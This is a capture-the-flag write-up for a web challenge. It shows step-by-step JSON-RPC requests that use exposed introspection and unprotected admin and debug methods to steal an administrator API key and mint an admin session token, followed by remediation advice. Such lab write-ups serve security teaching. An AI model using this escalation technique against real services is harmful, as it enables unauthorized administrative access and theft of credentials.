# 01 — Birth of an Admin

- **Challenge Name:** Birth of an Admin
- **Security Category:** Web / API & JSON-RPC Security (Broken Access Control, Deprecated Method Exposure)
- **Flag:** `HQ11{REDACTED}`

---

## Objective & Vulnerability Summary

The target web application exposes a public API portal with an unauthenticated/guest login flow and a restricted `/secrets` endpoint reserved for administrators. While standard REST endpoints only expose benign service metadata, an HTTP `Link` response header reveals a gated service-discovery document that lists a JSON-RPC 2.0 endpoint and a deprecated introspection method.

The core vulnerability is **Broken Access Control (CWE-284 / OWASP API1 & API5)** combined with **Improper Inventory Management (API9)**: internal administrative and debugging RPC methods (`admin.getUserDetails` and `debug.getSessionToken`) remained registered in production without enforcing `requiresAdmin` authorization checks, allowing a low-privilege user to retrieve an administrator API key and mint an admin session token.

---

## Investigation & Exploitation Methodology

### 1. Guest Authentication & Header Enumeration
Authenticate using the provided guest account via `POST /api/auth/login` to obtain a standard user Bearer token (`role: "user"`). Accessing `/secrets` returns an authorization prompt indicating admin privileges are required, while referencing `/api/docs`.

Querying the documented API endpoints reveals a non-obvious discovery pointer in the HTTP response headers:

```http
GET /api/docs HTTP/1.1
Host: <challenge-host>

HTTP/1.1 200 OK
Link: </_discovery>; rel="service-desc"
```

The same `Link` header is also present on `GET /api/v1/services`.

### 2. Service Discovery & JSON-RPC Introspection
Accessing `/_discovery` initially returns `401 Unauthorized` with a human-verification gate at `/_discovery/captcha`. After completing the verification challenge in the browser to obtain a valid `X-Discovery-Token`, fetching `GET /_discovery` returns the hidden API specification, which documents:
- A JSON-RPC 2.0 endpoint at `POST /api/rpc`
- A deprecated introspection method named `system.listAllMethods`

### 3. Enumerating Registered RPC Methods
Invoking `system.listAllMethods` on `POST /api/rpc` returns the full registry of 15 backend methods along with their authorization metadata:

```json
POST /api/rpc HTTP/1.1
Host: <challenge-host>
Authorization: Bearer <USER_SESSION_TOKEN>
Content-Type: application/json

{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "system.listAllMethods",
  "params": {}
}
```

Inspecting the returned method descriptors reveals two sensitive internal methods flagged with `requiresAdmin: false`:
- `admin.getUserDetails`
- `debug.getSessionToken`

### 4. Privilege Escalation via Unprotected RPC Methods
First, query `admin.getUserDetails` for `userId: 1` (the primary administrator account) to extract the admin user's `apiKey`:

```json
POST /api/rpc HTTP/1.1
Host: <challenge-host>
Authorization: Bearer <USER_SESSION_TOKEN>
Content-Type: application/json

{
  "jsonrpc": "2.0",
  "id": 2,
  "method": "admin.getUserDetails",
  "params": { "userId": 1 }
}
```

Next, pass the retrieved administrator `apiKey` to `debug.getSessionToken` to generate a valid `admin` session token:

```json
POST /api/rpc HTTP/1.1
Host: <challenge-host>
Authorization: Bearer <USER_SESSION_TOKEN>
Content-Type: application/json

{
  "jsonrpc": "2.0",
  "id": 3,
  "method": "debug.getSessionToken",
  "params": { "apiKey": "<REDACTED_ADMIN_API_KEY>" }
}
```

### 5. Retrieving the Protected Resource
Supply the elevated `session_token` cookie when requesting `GET /secrets`:

```bash
curl -s "http://<challenge-host>/secrets" \
  -H "Cookie: session_token=<REDACTED_ADMIN_SESSION_TOKEN>"
```

The server confirms administrative access and returns the flag: `HQ11{REDACTED}`.

---

## Remediation & Security Takeaway

1. **Enforce Authorization at Every Method Handler (Deny by Default):** Every RPC method—especially `admin.*` and `debug.*` namespaces—must enforce server-side role/permission checks independently of client-side UI or API gateway routing.
2. **Disable Debug & Introspection Endpoints in Production:** Remove `debug.*` token-minting utilities and `system.listAllMethods` introspection from production builds.
3. **Never Rely on Obscurity or Bot Gates for Access Control:** Placing an endpoint behind a `Link` header or CAPTCHA (`/_discovery/captcha`) does not protect broken authorization logic underneath.
4. **Avoid Returning Long-Lived Secrets in Profile Queries:** User detail endpoints should never return raw `apiKey` values in plaintext responses.
